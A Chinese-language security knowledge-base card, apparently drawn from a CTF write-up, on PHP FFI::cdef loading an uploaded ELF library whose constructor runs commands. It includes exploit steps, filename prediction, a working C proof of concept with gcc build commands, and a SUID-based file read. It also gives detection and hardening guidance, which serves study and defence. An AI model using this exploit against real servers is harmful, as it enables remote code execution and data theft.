---
id: web-php-rce-ffi-cdef-uploaded-shared-library-constructor
title: PHP FFI 加载上传的 ELF 共享库：FFI::cdef 以可控路径 dlopen，ELF constructor 在加载时直接执行命令
type: scenario
domain: web
path: web/php/rce
technique: php-ffi-cdef-uploaded-shared-library-constructor-rce
tags:
- php
- ffi
- cdef
- shared-library
- elf
- constructor
- upload
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1277
  verified_at: '2026-12-14T23:54:27+08:00'
  notes: 已对照原文与 51 张图片（img_small 逐张）核对：firmware.php 仅限 1MB 与前 4 字节 \x7fELF，文件名 md5(mt_rand().$_SESSION['user']).'.elf'，FFI::cdef("extern char * version;", $firmware_filename) 后 FFI::string($elf->version) 回显；ELF constructor 用 popen('find / -user root -perm -4000') 写 version 并在响应回显（图43），再以 SUID tac 读 /flag；PHP 7.4+ FFI 为前提，原文未标注受影响版本，无 affected_versions；dedup=1 为自身匹配，其余 related 为不同机制（disable_functions FFI/LD_PRELOAD）
url: /docs/web/php/rce/web-php-rce-ffi-cdef-uploaded-shared-library-constructor/
draft: false
kb_aliases:
- PHP FFI 加载上传 .so
- FFI::cdef 上传 ELF getshell
- PHP FFI constructor RCE
- 固件 ELF 上传 FFI 加载
- ff ELF 共享库 constructor
- PHP FFI dlopen 上传文件
---

## 一句话结论

PHP 7.4+ 应用若提供“上传 ELF/固件后由 `FFI::cdef("extern char * version;", <上传文件路径>)` 加载读取版本”的功能，且上传只校验 ELF 魔数（`\x7fELF`）与大小，攻击者可上传自编共享库：`FFI::cdef` 触发 `dlopen`，库中的 `__attribute__((constructor))` 函数会在加载瞬间以 PHP 进程权限执行任意命令；把命令输出写入 cdef 声明的 `version` 全局变量即可从响应回显，或直接写文件/回连。

## 原理

- **FFI::cdef 的第二个参数是共享库路径**：`FFI::cdef($code, $lib)` 会按声明加载并链接指定 `.so`/ELF 共享库（内部 `dlopen`）；应用把用户上传的文件路径传给该参数时，加载的库完全由攻击者控制。
- **ELF constructor 在 dlopen 时自动执行**：GCC 的 `__attribute__((constructor))` 会注册到 `.init_array`，动态链接器在加载共享库时即调用这些函数，不需要 PHP 显式调用库里的任何符号；因此仅“加载版本库”就足以触发代码执行。
- **回显/外带通道**：应用的声明 `extern char * version;` 让 PHP 读取库导出的 `version` 变量并用 `FFI::string($elf->version)` 返回。攻击者的 constructor 可把命令输出写入名为 `version` 的全局缓冲区（或直接 `system("... > web目录/out.txt")`），响应即带回结果；也可反向 shell/写 webshell。
- **上传校验不足以阻止**：只检查大小（≤1MB）与文件头 4 字节 `\x7fELF`，任意合法 ELF 共享库都能通过；文件名常用 `md5(mt_rand().$username).".elf"` 这类可预测随机数拼接，攻击者可在本地用同版本 PHP `mt_srand(time()); md5(mt_rand().'<user>')` 复现路径（或从响应/报错获得）。
- **权限前提**：该功能通常要求登录/管理员权限（原文先泄露 admin 密码后登录），或任何能触达该上传接口的用户；执行上下文是 PHP 进程（如 www-data），若要读 root-only 文件需再借 SUID 程序（原文用 SUID 的 `/usr/bin/tac`）。

## 触发条件

- PHP 7.4+ 且 FFI 扩展可用（`ffi.enable=On`）。
- 应用存在接受 ELF 文件上传的功能，且随后把上传文件路径作为 `FFI::cdef(..., $lib)` 的库路径加载（版本查询/插件/固件等）。
- 上传校验仅检查 ELF 魔数/大小，未做签名/白名单/内容校验；文件名可预测或可获取。
- 攻击者能访问该功能（登录/管理员，或未授权可达）。

## 利用步骤

1. 审计源码确认“上传 ELF → 存到 uploads/firmware/ → `FFI::cdef("extern char * version;", $file)` → `FFI::string($elf->version)`”链路与上传校验（仅 `\x7fELF` 魔数与大小）。
2. 编写恶意共享库：导出一个 `char *version`（或 `char _version[...]` 加 `char *version = _version;`），用 `__attribute__((constructor))` 在加载时执行命令并把输出写入 version，或直接 `system` 写到 Web 可读目录。
3. 编译：`gcc -shared -fPIC -o evil.so evil.c`。
4. 预测/获取服务器保存的文件名（如 `md5(mt_rand().$user).".elf"`，本地 `mt_srand(time()); md5(mt_rand().'<user>')` 复现；必要时暴力时间窗口），上传 evil.so。
5. 访问固件版本查询接口（或等待应用加载该文件），`FFI::cdef` 触发 dlopen → constructor 执行；从版本号响应/落地文件读取命令输出。
6. 如需读 root 文件：`find / -user root -perm -4000` 找 SUID 程序，用其读取受限文件（原文 `/usr/bin/tac /flag`）。

## PoC

```c
// evil.c —— 加载即执行；把命令输出写入 version 供 PHP FFI::string 回显
#include <stdio.h>
#include <string.h>
char _version[0x500];
char *version = _version;
__attribute__((constructor)) void run(void) {
  memset(version, 0, 0x500);
  FILE *fp = popen("find / -user root -perm -4000", "r");
  if (fp) { fread(version, 1, 0x500, fp); pclose(fp); }
}
// 也可直接落文件： system("id > /var/www/html/uploads/firmware/out.txt");
```

```bash
gcc -shared -fPIC -o evil.so evil.c
# 上传 evil.so 到固件/版本上传接口，再请求版本查询（FETCH /hotload.php?page=firmware...）
```

说明：原文在“固件版本查询”功能上用该方式执行 `find / -user root -perm -4000`，响应 `info` 字段直接返回了 SUID 列表，随后用 SUID 的 tac 读取 flag。`version` 变量名/类型与文件名规则需按目标应用的 FFI 声明调整。

## 变体与关联

- **与 disable_functions FFI 卡区分**：[[web-php-rce-disable-functions-ffi-cdef-system]] 是 FFI::cdef 直接声明 libc `system` 绕过 disable_functions（不涉及上传/加载攻击者库）；本卡是上传 ELF 由应用 FFI 加载、构造器执行，入口与前提不同。
- **其他上传 .so 加载变体**：把 .so 作为 PHP 扩展经 FastCGI/php.ini 配置加载见 [[web-php-rce-fastcgi-php-admin-value-extension-so]]；LD_PRELOAD 变体见 [[web-php-rce-disable-functions-ld-preload]]。
- **变体（入口）**：未授权/普通用户可上传的固件、插件、语音模型等功能都可能把路径交给 FFI 或 dlopen；文件名不可预测时可先用文件读取/泄露接口取真实路径。
- **边界**：FFI 未启用、库路径不可控、上传做签名/扩展白名单校验、或加载前校验 ELF 段/来源时失败；PHP 进程权限不足只能读其可读文件（SUID 可再提权）。

## 检测与防御

- **加固**：不要让用户上传的文件进入 `FFI::cdef`/`dlopen` 的路径；确需加载的库做签名与白名单校验、存放在只读目录并校验哈希；上传目录禁止执行且与 PHP 可加载路径隔离；关闭不必要的 FFI（`ffi.enable=Off`）。
- **检测**：上传目录出现 `.elf/.so` 文件；PHP 进程 `dlopen` 用户目录下的库（auditd/strace 监控）；请求中出现 `FFI::cdef` 且第二参数指向 uploads 目录；PHP 进程派生 shell/popen 子进程（`find`、`tac`、`nc`）。
- **应急**：确认后删除恶意 ELF 与落地文件，审计上传日志与请求来源，检查是否已用 SUID 程序读取敏感文件。
